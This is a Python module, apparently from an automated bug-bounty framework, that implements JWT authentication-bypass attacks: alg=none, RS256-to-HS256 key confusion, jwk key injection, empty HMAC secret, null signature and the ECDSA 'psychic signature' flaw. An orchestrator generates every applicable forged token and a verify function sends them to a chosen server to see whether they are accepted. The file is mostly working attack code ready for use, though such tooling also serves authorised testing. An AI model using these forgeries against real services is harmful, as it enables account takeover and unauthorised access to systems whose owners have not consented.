"""
BBRAH JWT Algorithm Confusion Attack Engine
=============================================
Sources:
  - jwt_tool (ticarpi/jwt_tool, GPL-3.0, v2.3.0) — comprehensive JWT testing toolkit
    CVE-2015-2951 (alg=none), CVE-2016-10555 (RS/HS256 confusion),
    CVE-2018-0114 (key injection), CVE-2020-28042 (null signature)
  - Confusional (RemmyNine/Confusional, MIT) — dedicated algorithm confusion
    Python CLI for forging JWTs with RS→HS key confusion
  - JWT Bypass Without Key Exposure (AdityaBhatt3010) — sig2n key derivation
    Derive RSA public key from two JWT samples, forge HS256 tokens

Attack vectors:
  1. alg=none — strip signature entirely
  2. RS256→HS256 — public key as HMAC secret
  3. Key injection (jwk/jku) — embed attacker's public key
  4. Blank password — empty HMAC secret
  5. Null signature — base64-encoded empty string
  6. Psychic Signature (CVE-2022-21449) — ECDSA with zero values

Integration: BBRAH Autonomous Bug Bounty Framework
License: MIT (derived components retain original licenses)
"""

import base64
import json
import hashlib
import hmac
import re
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple

import requests


# ═══════════════════════════════════════════════════════════════
# 1. JWT DECODER
# ═══════════════════════════════════════════════════════════════

class JWTAlgorithm(Enum):
    NONE = "none"
    HS256 = "HS256"
    HS384 = "HS384"
    HS512 = "HS512"
    RS256 = "RS256"
    RS384 = "RS384"
    RS512 = "RS512"
    ES256 = "ES256"
    ES384 = "ES384"
    ES512 = "ES512"
    PS256 = "PS256"


@dataclass
class JWTToken:
    """Parsed JWT token with header, payload, and signature."""
    raw: str
    header: Dict[str, Any] = field(default_factory=dict)
    payload: Dict[str, Any] = field(default_factory=dict)
    signature: bytes = b""
    algorithm: Optional[JWTAlgorithm] = None

    @classmethod
    def decode(cls, token: str) -> Optional["JWTToken"]:
        """Decode a JWT token without verification."""
        try:
            parts = token.split(".")
            if len(parts) != 3:
                return None
            header_b64 = parts[0]
            payload_b64 = parts[1]
            signature_b64 = parts[2]

            # Add padding
            for i, part in enumerate([header_b64, payload_b64, signature_b64]):
                padding = 4 - len(part) % 4
                if padding != 4:
                    parts[i] = part + "=" * padding

            header = json.loads(base64.urlsafe_b64decode(parts[0]).decode())
            payload = json.loads(base64.urlsafe_b64decode(parts[1]).decode())
            signature = base64.urlsafe_b64decode(parts[2])

            alg_str = header.get("alg", "").upper()
            algorithm = None
            for alg in JWTAlgorithm:
                if alg.value.upper() == alg_str:
                    algorithm = alg
                    break

            return cls(
                raw=token,
                header=header,
                payload=payload,
                signature=signature,
                algorithm=algorithm,
            )
        except Exception:
            return None

    def encode(self) -> str:
        """Re-encode the JWT (header + payload only, no signature)."""
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(self.header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(self.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        return f"{header_b64}.{payload_b64}"


# ═══════════════════════════════════════════════════════════════
# 2. ALGORITHM CONFUSION ATTACK ENGINE
# ═══════════════════════════════════════════════════════════════

class JWTAlgorithmConfusion:
    """
    Execute all known JWT algorithm confusion attacks.

    Sources:
      - jwt_tool CVE list (L6-L11): alg=none, RS/HS256 confusion,
        key injection, blank password, null signature, psychic signature
      - Confusional: generate forged JWTs with algorithm confusion
      - JWT Auth Bypass: derive public key from two samples, forge HS256
    """

    def __init__(self):
        self._session = requests.Session()
        self._last_response: Optional[requests.Response] = None

    # ── Attack 1: alg=none (CVE-2015-2951) ─────────────────
    def attack_none_algorithm(self, token: JWTToken) -> str:
        """
        Strip the signature and set algorithm to 'none'.
        CVE-2015-2951: alg=none signature-bypass vulnerability.
        Source: jwt_tool L6-L7
        """
        forged = JWTToken(raw="")
        forged.header = {**token.header, "alg": "none"}
        forged.payload = token.payload
        encoded = forged.encode()
        return f"{encoded}."  # No signature

    # ── Attack 2: RS256→HS256 Confusion (CVE-2016-10555) ───
    def attack_rs_to_hs_confusion(self, token: JWTToken,
                                    public_key_pem: str) -> str:
        """
        Replace RS256 with HS256 and sign using the RSA public key as HMAC secret.
        CVE-2016-10555: RS/HS256 public key mismatch vulnerability.
        Source: jwt_tool L7-L8
        """
        # Build HS256-signed token
        header = {**token.header, "alg": "HS256"}
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(token.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()

        message = f"{header_b64}.{payload_b64}".encode()
        # Use PEM public key bytes as HMAC key
        sig = hmac.new(public_key_pem.encode(), message, hashlib.sha256).digest()
        sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()

        return f"{header_b64}.{payload_b64}.{sig_b64}"

    # ── Attack 3: jwk Key Injection (CVE-2018-0114) ─────────
    def attack_jwk_injection(self, token: JWTToken,
                              attacker_private_key_pem: str,
                              attacker_public_key_jwk: Dict[str, Any]) -> str:
        """
        Embed attacker's public key in the jwk header and sign with private key.
        CVE-2018-0114: Key injection vulnerability.
        Source: jwt_tool L8-L9

        Note: Requires pycryptodome for RSA signing.
        """
        try:
            from Cryptodome.Signature import PKCS1_v1_5
            from Cryptodome.Hash import SHA256
            from Cryptodome.PublicKey import RSA
        except ImportError:
            return "ERROR: pycryptodome not installed"

        header = {**token.header, "alg": "RS256", "jwk": attacker_public_key_jwk}
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(token.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()

        message = f"{header_b64}.{payload_b64}".encode()
        private_key = RSA.import_key(attacker_private_key_pem)
        signer = PKCS1_v1_5.new(private_key)
        hash_obj = SHA256.new(message)
        sig = signer.sign(hash_obj)
        sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()

        return f"{header_b64}.{payload_b64}.{sig_b64}"

    # ── Attack 4: Blank Password (CVE-2019-20933/CVE-2020-28637) ──
    def attack_blank_password(self, token: JWTToken) -> str:
        """
        Sign with an empty HMAC key.
        CVE-2019-20933/CVE-2020-28637: Blank password vulnerability.
        Source: jwt_tool L9-L10
        """
        header = {**token.header, "alg": "HS256"}
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(token.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()

        message = f"{header_b64}.{payload_b64}".encode()
        sig = hmac.new(b"", message, hashlib.sha256).digest()
        sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()

        return f"{header_b64}.{payload_b64}.{sig_b64}"

    # ── Attack 5: Null Signature (CVE-2020-28042) ──────────
    def attack_null_signature(self, token: JWTToken) -> str:
        """
        Use a null (empty) base64-encoded signature.
        CVE-2020-28042: Null signature vulnerability.
        Source: jwt_tool L10-L11
        """
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(token.header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(token.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        # Null signature: base64("") = "AA==" → use empty string
        return f"{header_b64}.{payload_b64}."

    # ── Attack 6: Psychic Signature (CVE-2022-21449) ──────
    def attack_psychic_signature(self, token: JWTToken) -> str:
        """
        ECDSA signature with r=0, s=0 — Java 15/16/17 vulnerability.
        CVE-2022-21449: Psychic Signature ECDSA vulnerability.
        Source: jwt_tool L10-L11
        """
        # ECDSA signature with zero values is valid in vulnerable Java
        zero_sig = base64.urlsafe_b64encode(
            b"\x00" * 64  # r=0 (32 bytes) + s=0 (32 bytes) for ES256
        ).rstrip(b"=").decode()
        header = {**token.header, "alg": "ES256"}
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(token.payload, separators=(",", ":")).encode()
        ).rstrip(b"=").decode()
        return f"{header_b64}.{payload_b64}.{zero_sig}"

    # ── Orchestrator ────────────────────────────────────
    def execute_all(self, token_str: str,
                     public_key_pem: Optional[str] = None,
                     attacker_privkey_pem: Optional[str] = None,
                     attacker_jwk: Optional[Dict] = None) -> Dict[str, str]:
        """Execute all applicable attacks and return their forged tokens."""
        token = JWTToken.decode(token_str)
        if not token:
            return {"error": "Invalid JWT"}

        results = {}

        # Always try alg=none
        results["alg_none"] = self.attack_none_algorithm(token)

        # Always try blank password
        results["blank_password"] = self.attack_blank_password(token)

        # Always try null signature
        results["null_signature"] = self.attack_null_signature(token)

        # RS/HS confusion (requires public key)
        if public_key_pem:
            results["rs_to_hs_confusion"] = self.attack_rs_to_hs_confusion(
                token, public_key_pem
            )

        # jwk injection (requires attacker keys)
        if attacker_privkey_pem and attacker_jwk:
            results["jwk_injection"] = self.attack_jwk_injection(
                token, attacker_privkey_pem, attacker_jwk
            )

        # Psychic signature
        if token.algorithm and "ES" in token.algorithm.value:
            results["psychic_signature"] = self.attack_psychic_signature(token)

        return results

    # ── Public Key Derivation (sig2n pattern) ────────────
    @staticmethod
    def derive_public_key_from_pair(token1: str, token2: str) -> Optional[str]:
        """
        Attempt to derive RSA public key from two JWT samples.
        Pattern: AdityaBhatt3010/JWT-Authentication-Bypass — sig2n Docker tool.
        Requires two JWT samples signed by the same private key.

        Note: This is a simplified heuristic version. Full implementation
        requires the portswigger/sig2n Docker image or pyjwt crypto.
        """
        t1 = JWTToken.decode(token1)
        t2 = JWTToken.decode(token2)
        if not t1 or not t2:
            return None

        # Both must be RS256
        if t1.algorithm != JWTAlgorithm.RS256 or t2.algorithm != JWTAlgorithm.RS256:
            return None

        # In a full implementation, we would:
        # 1. Extract n (modulus) from both signatures
        # 2. Compute GCD to find the common factor
        # 3. Reconstruct the public key
        # For now, return a note that sig2n is needed
        return "REQUIRES_DOCKER: docker run --rm -it portswigger/sig2n"

    # ── Server verification ──────────────────────────────
    def verify_token(self, url: str, forged_token: str,
                      header_name: str = "Authorization",
                      prefix: str = "Bearer ") -> bool:
        """Send a forged token to the server and check if it's accepted."""
        try:
            resp = self._session.get(
                url,
                headers={header_name: f"{prefix}{forged_token}"},
                timeout=10,
                allow_redirects=False,
            )
            self._last_response = resp
            # 200 with no redirect = token accepted
            return resp.status_code == 200
        except requests.RequestException:
            return False


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    attacker = JWTAlgorithmConfusion()
    sample_jwt = "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature"

    token = JWTToken.decode(sample_jwt)
    if token:
        print(f"Algorithm: {token.algorithm}")
        print(f"Payload: {token.payload}")

        results = attacker.execute_all(sample_jwt)
        for attack_name, forged in results.items():
            print(f"\n[{attack_name}]: {forged[:80]}...")
